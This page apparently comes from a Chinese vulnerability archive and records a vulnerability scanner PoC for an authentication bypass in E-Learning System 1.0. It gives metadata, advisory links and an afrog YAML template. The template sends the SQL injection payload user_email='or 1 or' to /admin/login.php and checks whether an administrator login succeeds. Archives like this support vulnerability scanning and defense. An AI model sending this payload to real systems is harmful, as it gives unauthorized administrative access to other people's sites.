---
title: 'e-learning-system-authentication-bypass-rce: E-Learning System 1.0 - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: ''
product: E-Learning System 1.0
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-learning-system-authentication-bypass-rce.yaml
biupoc_url: https://poc.biu.life/ti/-XtUVKqYf5slxgU90JaiUPPR68ktx4CeODSfLidao6ji8ipdKx1FH9Bvh1C6pdAIXsRaS645630BXYfWn1mPjE_-VcPF2ziVIAYbwkqiqgyJRgEznX3DasxAQeo
references:
- https://www.exploit-db.com/exploits/49434
- https://www.vulncheck.com/advisories/elearning-script-authentication-bypass
- https://github.com/advisories/GHSA-92fh-pv8f-mv7c
- https://www.exploit-db.com/exploits/49324
- https://www.bubbleslearn.ir/exploit-db/view/VXAAUg==
---

# e-learning-system-authentication-bypass-rce: E-Learning System 1.0 - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-XtUVKqYf5slxgU90JaiUPPR68ktx4CeODSfLidao6ji8ipdKx1FH9Bvh1C6pdAIXsRaS645630BXYfWn1mPjE_-VcPF2ziVIAYbwkqiqgyJRgEznX3DasxAQeo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：E-Learning System 1.0
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

E-Learning System 1.0-通过SQL注入+远程代码执行绕过身份验证

## PoC

```yaml
id: e-learning-system-authentication-bypass-rce

info:
  name: E-Learning System 1.0 - Authentication Bypass
  author: daffainfo
  severity: critical
  verified: false
  description: |-
    E-Learning System 1.0-通过SQL注入+远程代码执行绕过身份验证
  reference:
    - https://www.exploit-db.com/exploits/49434
  tags: ecology,sqli
  created: 2023/06/23

rules:
  r0:
    request:
      method: POST
      path: /admin/login.php
      headers:
        Cookie: PHPSESSID=d794ba06fcba883d6e9aaf6e528b0733
      body: |
        user_email='or 1 or'&user_pass=lol&btnLogin=
    expression: response.body.bcontains(b'You login as Administrator.')
expression: r0()
```

独立文件：[`pocs/2025/2025_e-learning-system-authentication-bypass-rce-e-learning-system-1-0-authentication-bypass.yaml`](../../pocs/2025/2025_e-learning-system-authentication-bypass-rce-e-learning-system-1-0-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-learning-system-authentication-bypass-rce.yaml
- https://www.exploit-db.com/exploits/49434
- https://www.vulncheck.com/advisories/elearning-script-authentication-bypass
- https://github.com/advisories/GHSA-92fh-pv8f-mv7c
- https://www.exploit-db.com/exploits/49324
- https://www.bubbleslearn.ir/exploit-db/view/VXAAUg==
